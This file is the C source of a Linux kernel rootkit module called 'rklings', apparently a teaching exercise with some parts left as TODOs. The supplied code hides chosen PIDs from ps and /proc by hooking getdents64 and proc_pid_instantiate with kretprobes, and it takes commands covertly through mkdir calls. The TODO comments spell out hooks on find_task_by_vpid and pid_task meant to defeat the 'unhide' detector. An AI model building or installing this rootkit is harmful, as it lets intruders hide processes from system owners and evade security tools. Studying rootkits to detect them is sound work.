// SPDX-License-Identifier: GPL-2.0
#include <linux/types.h>
#include <linux/dcache.h>
#include <linux/dirent.h>
#include <linux/err.h>
#include <linux/init.h>
#include <linux/kprobes.h>
#include <linux/module.h>
#include <linux/pid.h>
#include <linux/printk.h>
#include <linux/ptrace.h>
#include <linux/sched.h>
#include <linux/slab.h>
#include <linux/spinlock.h>
#include <linux/string.h>
#include <linux/uaccess.h>

#define RK_PREFIX     "rklings."
#define RK_PREFIX_LEN 8
#define RK_PATH_MAX   128
#define RK_TARGET_MAX 32
#define RK_NAME_MAX   64

struct rk_target_list {
	spinlock_t lock;
	char targets[RK_TARGET_MAX][RK_NAME_MAX];
	int count;
};

static struct rk_target_list pid_targets;

static int rk_target_add(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	int ret = 0;

	spin_lock_irqsave(&list->lock, flags);
	if (list->count >= RK_TARGET_MAX) {
		ret = -ENOSPC;
		goto out;
	}
	strscpy(list->targets[list->count], name, RK_NAME_MAX);
	list->count++;
out:
	spin_unlock_irqrestore(&list->lock, flags);
	return ret;
}

static int rk_target_remove(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	int i, ret = -ENOENT;

	spin_lock_irqsave(&list->lock, flags);
	for (i = 0; i < list->count; i++) {
		if (strcmp(list->targets[i], name) != 0)
			continue;
		if (i < list->count - 1)
			memmove(&list->targets[i], &list->targets[i + 1],
				(list->count - i - 1) * RK_NAME_MAX);
		list->count--;
		ret = 0;
		break;
	}
	spin_unlock_irqrestore(&list->lock, flags);
	return ret;
}

static bool rk_target_match(struct rk_target_list *list, const char *name)
{
	unsigned long flags;
	bool found = false;
	int i;

	spin_lock_irqsave(&list->lock, flags);
	for (i = 0; i < list->count; i++) {
		if (strcmp(list->targets[i], name) == 0) {
			found = true;
			break;
		}
	}
	spin_unlock_irqrestore(&list->lock, flags);
	return found;
}

/* Match a numeric PID against the target list by its decimal text, the same
 * form mkdir rklings.h.i.<pid> stored.  A non-positive PID can never be a
 * target, so it is rejected without taking the lock.
 */
static bool __maybe_unused rk_pid_is_target(pid_t pid)
{
	char name[RK_NAME_MAX];

	if (pid <= 0)
		return false;
	snprintf(name, sizeof(name), "%d", pid);
	return rk_target_match(&pid_targets, name);
}

/* ---- getdents64 interception (supplied) ----
 * This is the L11 listing filter.  It trims a hidden PID out of the buffer
 * that reading the /proc directory returns, so ps and ls /proc do not print
 * it.  It is a listing filter: it changes what an enumeration returns, not
 * whether a direct /proc/<pid> access resolves.
 */

struct getdents_data {
	void __user *ubuf;
};

static int getdents_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct getdents_data *data;
	struct pt_regs *uregs;

	data = (struct getdents_data *)ri->data;

	/* __x64_sys_getdents64 wraps its args in nested pt_regs */
	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 1;

	data->ubuf = (void __user *)uregs->si;
	return 0;
}

static int getdents_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct getdents_data *data;
	struct linux_dirent64 *d;
	long total, new_total, off;
	char *kbuf;

	data = (struct getdents_data *)ri->data;
	total = regs_return_value(regs);
	if (total <= 0)
		return 0;

	kbuf = kmalloc(total, GFP_ATOMIC);
	if (!kbuf)
		return 0;

	if (copy_from_user(kbuf, data->ubuf, total)) {
		kfree(kbuf);
		return 0;
	}

	off = 0;
	new_total = total;
	while (off < new_total) {
		unsigned short reclen;

		d = (struct linux_dirent64 *)(kbuf + off);
		reclen = d->d_reclen;
		if (reclen < offsetof(struct linux_dirent64, d_name) + 1 ||
		    reclen > new_total - off ||
		    !memchr(d->d_name, '\0',
			    reclen - offsetof(struct linux_dirent64, d_name))) {
			kfree(kbuf);
			return 0;
		}
		if (rk_target_match(&pid_targets, d->d_name)) {
			long remaining = new_total - off - reclen;

			if (remaining > 0)
				memmove(kbuf + off, kbuf + off + reclen,
					remaining);
			new_total -= reclen;
		} else {
			off += reclen;
		}
	}

	if (new_total != total) {
		if (copy_to_user(data->ubuf, kbuf, new_total))
			new_total = -EFAULT;
		regs_set_return_value(regs, new_total);
	}

	kfree(kbuf);
	return 0;
}

static struct kretprobe getdents_probe = {
    .handler = getdents_return,
    .entry_handler = getdents_entry,
    .data_size = sizeof(struct getdents_data),
    .maxactive = 20,
    .kp.symbol_name = "__x64_sys_getdents64",
};

/* ---- proc_pid_instantiate interception (supplied, from L25) ----
 * proc_pid_instantiate builds the dentry for one /proc/<pid> directory.  The
 * direct-access path (proc_pid_lookup) and the readdir path (proc_fill_cache)
 * both reach it, so denying here closes both at their one shared source.  On a
 * match the function has already populated and cached the dentry, so we unhash
 * it with d_drop and return ERR_PTR(-ENOENT).  This is the L25 capability,
 * carried here so a hidden PID stays clean under unhide's /proc tests too.
 */

struct proc_instantiate_data {
	struct dentry *dentry;
	bool deny;
};

static int proc_instantiate_entry(struct kretprobe_instance *ri,
				  struct pt_regs *regs)
{
	struct proc_instantiate_data *data;
	struct dentry *dentry;
	char name[RK_NAME_MAX];

	data = (struct proc_instantiate_data *)ri->data;
	data->deny = false;

	dentry = (struct dentry *)regs_get_kernel_argument(regs, 0);
	if (!dentry)
		return 0;

	if (strscpy(name, (const char *)dentry->d_name.name, sizeof(name)) < 0)
		return 0;

	if (rk_target_match(&pid_targets, name)) {
		data->dentry = dentry;
		data->deny = true;
	}

	return 0;
}

static int proc_instantiate_return(struct kretprobe_instance *ri,
				   struct pt_regs *regs)
{
	struct proc_instantiate_data *data;

	data = (struct proc_instantiate_data *)ri->data;
	if (!data->deny)
		return 0;

	d_drop(data->dentry);
	regs_set_return_value(regs, (unsigned long)ERR_PTR(-ENOENT));
	return 0;
}

static struct kretprobe rk_proc_instantiate_probe = {
    .handler = proc_instantiate_return,
    .entry_handler = proc_instantiate_entry,
    .data_size = sizeof(struct proc_instantiate_data),
    .maxactive = 40,
    .kp.symbol_name = "proc_pid_instantiate",
};

/* ---- find_task_by_vpid interception (the exercise capability) ----
 * find_task_by_vpid turns a PID number into the task_struct behind it:
 *
 *     struct task_struct *find_task_by_vpid(pid_t vnr);
 *
 * It is the resolver the PID-targeting syscalls go through.  getpriority,
 * getpgid, getsid, and the whole sched_* family resolve their PID argument to a
 * task here, so a kretprobe that makes the function return NULL for a hidden
 * PID makes every one of those calls report ESRCH ("no such process").  unhide
 * runs each of those syscalls against every PID in its range and flags a PID
 * that answers but that ps does not list; returning NULL removes that answer.
 *
 * The lookup is called system-wide, so the entry handler captures the queried
 * PID and only arms the denial when that PID is one of ours.  Every other call
 * returns the real task untouched.
 */

struct rk_resolver_data {
	bool deny;
};

static int rk_resolver_entry(struct kretprobe_instance *ri,
			     struct pt_regs *regs)
{
	struct rk_resolver_data *data;
	pid_t vnr;

	data = (struct rk_resolver_data *)ri->data;
	data->deny = false;

	// TODO 1: decide whether this lookup must be denied.
	//
	// 1. Read the first argument, the queried pid_t, with
	//    regs_get_kernel_argument(regs, 0), and store it in vnr.
	// 2. If rk_pid_is_target(vnr) is true, set data->deny = true so the return
	//    handler turns the real task into NULL.
	//
	// This handler takes no lock and allocates nothing, so leaving data->deny
	// false and returning releases nothing.
	(void)vnr;

	return 0;
}

static int rk_resolver_return(struct kretprobe_instance *ri,
			      struct pt_regs *regs)
{
	struct rk_resolver_data *data;

	data = (struct rk_resolver_data *)ri->data;

	// TODO 2: turn a matched lookup into a miss.
	//
	// When data->deny is set, call regs_set_return_value(regs, 0) so
	// find_task_by_vpid returns NULL and the syscall reports ESRCH.  When it is
	// not set, leave the real return value in place.  There is nothing to free
	// on either path.

	return 0;
}

static struct kretprobe rk_resolver_probe = {
    .handler = rk_resolver_return,
    .entry_handler = rk_resolver_entry,
    .data_size = sizeof(struct rk_resolver_data),
    .maxactive = 40,
    .kp.symbol_name = "find_task_by_vpid",
};

/* ---- pid_task interception (the exercise capability) ----
 * The signal path does not call find_task_by_vpid.  kill(pid, 0), which unhide
 * uses to probe for a live PID, resolves its target one layer lower, at:
 *
 *     struct task_struct *pid_task(struct pid *pid, enum pid_type type);
 *
 * find_task_by_vpid wraps find_task_by_pid_ns, which calls pid_task, and all
 * three live in kernel/pid.c, so the compiler inlines pid_task into those
 * callers and a probe on pid_task never sees the get* and sched_* lookups.  kill
 * reaches pid_task from a different translation unit, so this probe does see
 * it.  That is why the two syscall vectors need two probes, not one.
 *
 * A struct pid carries several task links (PIDTYPE_PID, PIDTYPE_PGID, ...).
 * kill(pid, 0) asks for PIDTYPE_PID, so we only deny that type; denying the
 * others would hide the PID from process-group and session machinery it is not
 * the target of.  pid_vnr turns the struct pid back into the PID number the
 * caller sees, which we match against the target list.
 */

struct rk_signal_data {
	bool deny;
};

static int rk_signal_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_signal_data *data;
	struct pid *pid;
	enum pid_type type;

	data = (struct rk_signal_data *)ri->data;
	data->deny = false;

	// TODO 3: decide whether this resolution must be denied.
	//
	// 1. Read the second argument, the enum pid_type, with
	//    regs_get_kernel_argument(regs, 1).  kill(pid, 0) asks for PIDTYPE_PID,
	//    so if the type is not PIDTYPE_PID, return 0 and leave this resolution
	//    alone (nothing captured, nothing to release).
	// 2. Read the first argument, the struct pid *, with
	//    regs_get_kernel_argument(regs, 0).  If it is NULL, return 0.
	// 3. Turn it into the caller-visible PID number with pid_vnr(pid).  If
	//    rk_pid_is_target() of that number is true, set data->deny = true.
	(void)type;
	(void)pid;

	return 0;
}

static int rk_signal_return(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct rk_signal_data *data;

	data = (struct rk_signal_data *)ri->data;

	// TODO 4: turn a matched resolution into a miss.
	//
	// When data->deny is set, call regs_set_return_value(regs, 0) so pid_task
	// returns NULL and kill(pid, 0) reports ESRCH.  When it is not set, leave
	// the real return value in place.  There is nothing to free on either path.

	return 0;
}

static struct kretprobe rk_signal_probe = {
    .handler = rk_signal_return,
    .entry_handler = rk_signal_entry,
    .data_size = sizeof(struct rk_signal_data),
    .maxactive = 40,
    .kp.symbol_name = "pid_task",
};

/* ---- mkdir command dispatcher (supplied) ---- */

typedef int (*rk_handler_t)(const char *arg);

struct rk_cmd_entry {
	const char *key;
	rk_handler_t handler;
};

static int cmd_hide_pid(const char *arg)   { return rk_target_add(&pid_targets, arg); }
static int cmd_unhide_pid(const char *arg) { return rk_target_remove(&pid_targets, arg); }

static const struct rk_cmd_entry cmd_table[] = {
	{ "h.i", cmd_hide_pid },
	{ "u.i", cmd_unhide_pid },
};

static int rk_dispatch(const char *name)
{
	const struct rk_cmd_entry *best = NULL;
	int best_len = 0;
	const char *arg;
	int i;

	for (i = 0; i < ARRAY_SIZE(cmd_table); i++) {
		int klen = strlen(cmd_table[i].key);

		if (strncmp(name, cmd_table[i].key, klen) != 0)
			continue;
		if (name[klen] != '\0' && name[klen] != '.')
			continue;
		if (klen > best_len) {
			best = &cmd_table[i];
			best_len = klen;
		}
	}

	if (!best)
		return -ENOENT;

	arg = name[best_len] == '.' ? name + best_len + 1 : NULL;
	return best->handler(arg);
}

struct rk_mkdir_data {
	int result;
	bool intercepted;
};

static int rk_mkdir_do_entry(struct kretprobe_instance *inst,
			     const char __user *pathname)
{
	struct rk_mkdir_data *data;
	char buf[RK_PATH_MAX];
	long copied;

	data = (struct rk_mkdir_data *)inst->data;
	data->intercepted = false;

	copied = strncpy_from_user(buf, pathname, sizeof(buf));
	if (copied <= 0)
		return 0;

	if (strncmp(buf, RK_PREFIX, RK_PREFIX_LEN) != 0)
		return 0;

	data->result = rk_dispatch(buf + RK_PREFIX_LEN);
	data->intercepted = true;

	put_user('\0', (char __user *)pathname);
	return 0;
}

static int rk_mkdir_entry_mkdir(struct kretprobe_instance *inst,
				struct pt_regs *regs)
{
	struct pt_regs *uregs;

	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 0;
	return rk_mkdir_do_entry(inst, (const char __user *)uregs->di);
}

static int rk_mkdir_entry_mkdirat(struct kretprobe_instance *inst,
				  struct pt_regs *regs)
{
	struct pt_regs *uregs;

	uregs = (struct pt_regs *)regs_get_kernel_argument(regs, 0);
	if (!uregs)
		return 0;
	return rk_mkdir_do_entry(inst, (const char __user *)uregs->si);
}

static int rk_mkdir_return(struct kretprobe_instance *inst,
			   struct pt_regs *regs)
{
	struct rk_mkdir_data *data;

	data = (struct rk_mkdir_data *)inst->data;
	if (data->intercepted)
		regs_set_return_value(regs, (unsigned long)(long)data->result);
	return 0;
}

static struct kretprobe rk_mkdir_probe = {
    .kp.symbol_name = "__x64_sys_mkdir",
    .entry_handler = rk_mkdir_entry_mkdir,
    .handler = rk_mkdir_return,
    .data_size = sizeof(struct rk_mkdir_data),
    .maxactive = 8,
};

static struct kretprobe rk_mkdirat_probe = {
    .kp.symbol_name = "__x64_sys_mkdirat",
    .entry_handler = rk_mkdir_entry_mkdirat,
    .handler = rk_mkdir_return,
    .data_size = sizeof(struct rk_mkdir_data),
    .maxactive = 8,
};

/* ---- module lifecycle ----
 * The two new resolver probes register last and unregister first, so teardown
 * runs in the exact reverse of registration and every partial-init failure
 * unwinds only the probes already installed.
 */

static int __init rk_init(void)
{
	int ret;

	spin_lock_init(&pid_targets.lock);

	ret = register_kretprobe(&getdents_probe);
	if (ret)
		return ret;

	ret = register_kretprobe(&rk_proc_instantiate_probe);
	if (ret)
		goto fail_proc;

	ret = register_kretprobe(&rk_mkdir_probe);
	if (ret)
		goto fail_mkdir;

	ret = register_kretprobe(&rk_mkdirat_probe);
	if (ret)
		goto fail_mkdirat;

	ret = register_kretprobe(&rk_resolver_probe);
	if (ret)
		goto fail_resolver;

	ret = register_kretprobe(&rk_signal_probe);
	if (ret)
		goto fail_signal;

	pr_info("rklings: loaded\n");
	return 0;

fail_signal:
	unregister_kretprobe(&rk_resolver_probe);
fail_resolver:
	unregister_kretprobe(&rk_mkdirat_probe);
fail_mkdirat:
	unregister_kretprobe(&rk_mkdir_probe);
fail_mkdir:
	unregister_kretprobe(&rk_proc_instantiate_probe);
fail_proc:
	unregister_kretprobe(&getdents_probe);
	return ret;
}

static void __exit rk_exit(void)
{
	pr_info("rklings: unloaded\n");
	unregister_kretprobe(&rk_signal_probe);
	unregister_kretprobe(&rk_resolver_probe);
	unregister_kretprobe(&rk_mkdirat_probe);
	unregister_kretprobe(&rk_mkdir_probe);
	unregister_kretprobe(&rk_proc_instantiate_probe);
	unregister_kretprobe(&getdents_probe);
}

module_init(rk_init);
module_exit(rk_exit);

MODULE_LICENSE("GPL");
MODULE_DESCRIPTION("Hide a PID from PID-targeting syscalls");
